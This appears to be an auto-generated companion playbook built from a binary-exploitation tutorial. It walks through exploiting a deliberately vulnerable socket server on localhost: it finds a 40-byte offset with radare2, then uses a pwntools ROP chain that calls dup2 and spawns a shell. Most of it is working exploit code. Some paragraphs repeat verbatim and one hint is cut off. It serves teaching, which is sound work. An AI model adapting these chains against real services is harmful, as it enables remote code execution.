# Exploit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-ABE39B9E47885173`
> Repository: ir0nstone/cybersec-notes
> Original path: binexp/stack/exploiting-over-sockets/exploit.md
> Source: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/stack/exploiting-over-sockets/exploit.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** Unknown
**Difficulty:** 

## Description

I'll include source.c, but most of it is socket programming derived from here. The two relevent functions - vuln() and win() - I'll list below. {% file src="../../../.gitbook/assets/sockets.zip" caption="Sockets and File Descriptors" %} Quite literally an easy ret2win.

## Concept

I'll include source.c, but most of it is socket programming derived from here. The two relevent functions - vuln() and win() - I'll list below. {% file src="../../../.gitbook/assets/sockets.zip" caption="Sockets and File Descriptors" %} Quite literally an easy ret2win.

## Objective

Reproduce the documented solution for Exploit and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Source
- Exploitation
- Testing Offset
- Generate Exploit

## Tools

python, pwntools, file, radare2

## Phases

### exploitation: Source

I'll include source.c, but most of it is socket programming derived from here. The two relevent functions - vuln() and win() - I'll list below. {% file src="../../../.gitbook/assets/sockets.zip" caption="Sockets and File Descriptors" %} Quite literally an easy ret2win.

```c
void vuln(int childfd) {
    char buffer[30];

    read(childfd, buffer, 500);
    write(childfd, "Thanks!", 8);
}

void win() {
    system("/bin/sh");
}
```

### exploitation: Exploitation

Start the binary with ./vuln 9001. Basic setup, except it's a remote process:

```python
from pwn import *

elf = context.binary = ELF('./vuln')
p = remote('localhost', 9001)
```

### analysis: Testing Offset

I pass in a basic De Bruijn pattern and pause directly before: Once the pause() is reached, I hook on with radare2 and set a breakpoint at the ret. Ok, so the offset is 40.

```python
payload = b'AAABAACAADAAEAAFAAGAAHAAIAAJAAKAALAAMAANAAOAAPAAQAARAASAATAAUAAVAAWAAXAAYAAZAAaAAbAAcAAdAAeAAfAAgAAhAAiAAjAAkAAlAAmAAnAAoAApAAqAArAAsAAtAAuAAvAAwAAxAAyAAzAA1AA2AA3AA4AA5AA6AA7AA8AA9AA0ABBABCABDABEABFA'

pause()
p.sendline(payload)
```

**Expected:** $ r2 -d -A $(pidof vuln)

[0x7f741033bdee]> pdf @ sym.vuln
[...]
└           0x0040126b      c3             ret

[0x7f741033bdee]> db 0x0040126b
[0x7f741033bdee]> dc
hit breakpoint at: 40126b

[0x0040126b]> pxq @ rsp
0x7ffd323ee6f8  0x41415041414f4141  0x4153414152414151   AAOAAPAAQAARAASA
[...]

[0x0040126b]> wopO 0x41415041414f4141
40

### exploitation: Generate Exploit

Should be fairly simple, right? What the hell? But if we look on the server itself: A shell was popped there! This is the file descriptor issue we talked about before. So we have a shell, but no way to control it. Time to use dup2. {% hint style="info" %} I've simplified this challenge a lot by including a call to dup2() within the vulnerable binary, but normally you would leak libc via the GOT and then use libc's dup2() rather than the PLT; this walkthrough is about the basics, so I kept it as

```python
payload = flat(
    'A' * 40,
    elf.sym['win']
)

p.sendline(payload)
p.interactive()
```

### analysis: Using dup2\(\)

Since we need two parameters, we'll need to find a gadget for RDI and RSI. I'll use ROPgadget to find these. Plonk these values into the script. Now to get all the calls to dup2(). And wehey - the file descriptors were successfully duplicated!

```python
POP_RDI = 0x40150b 
POP_RSI_R15 = 0x401509
```

**Expected:** $ ROPgadget --binary vuln | grep "pop rdi"
0x000000000040150b : pop rdi ; ret

$ ROPgadget --binary vuln | grep "pop rsi"
0x0000000000401509 : pop rsi ; pop r15 ; ret

### analysis: Using dup2\(\) (command 2)

Since we need two parameters, we'll need to find a gadget for RDI and RSI. I'll use ROPgadget to find these. Plonk these values into the script. Now to get all the calls to dup2(). And wehey - the file descriptors were successfully duplicated!

```python
payload = flat(
    'A' * 40,

    POP_RDI,
    4,                  # newfd
    POP_RSI_R15,
    0,                  # oldfd -> stdin
    0,                  # junk r15
    elf.plt['dup2'],

    POP_RDI,
    4,                  # newfd
    POP_RSI_R15,
    1,                  # oldfd -> stdout
    0,                  # junk r15
    elf.plt['dup2'],

    elf.sym['win']
)

p.sendline(payload)
p.recvuntil('Thanks!\x00')
p.interactive()
```

**Expected:** $ ROPgadget --binary vuln | grep "pop rdi"
0x000000000040150b : pop rdi ; ret

$ ROPgadget --binary vuln | grep "pop rsi"
0x0000000000401509 : pop rsi ; pop r15 ; ret

### exploitation: Final Exploit

Perform the documented Final Exploit step.

```python
from pwn import *

elf = context.binary = ELF('./vuln')
p = remote('localhost', 9001)

POP_RDI = 0x40150b 
POP_RSI_R15 = 0x401509 

payload = flat(
    'A' * 40,

    POP_RDI,
    4,                  # newfd
    POP_RSI_R15,
    0,                  # oldfd -> stdin
    0,                  # junk r15
    elf.plt['dup2'],

    POP_RDI,
    4,                  # newfd
    POP_RSI_R15,
    1,                  # oldfd -> stdout
    0,                  # junk r15
    elf.plt['dup2'],

    elf.sym['win']
)

p.sendline(payload)
p.recvuntil('Thanks!\x00')
p.interactive()
```

### analysis: Pwntools' ROP

These kinds of chains are where pwntools' ROP capabilities really come into their own: Works perfectly and is much shorter and more readable!

```python
from pwn import *

elf = context.binary = ELF('./vuln')
p = remote('localhost', 9001)

rop = ROP(elf)
rop.raw('A' * 40)
rop.dup2(4, 0)
rop.dup2(4, 1)
rop.win()

p.sendline(rop.chain())
p.recvuntil('Thanks!\x00')
p.interactive()
```

## Source

- Repository: `ir0nstone/cybersec-notes`
- Path: `binexp/stack/exploiting-over-sockets/exploit.md`
- Commit: `9606cbb4d8cbef2cc7f33cc85e3391d218e576fa`
- URL: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/stack/exploiting-over-sockets/exploit.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
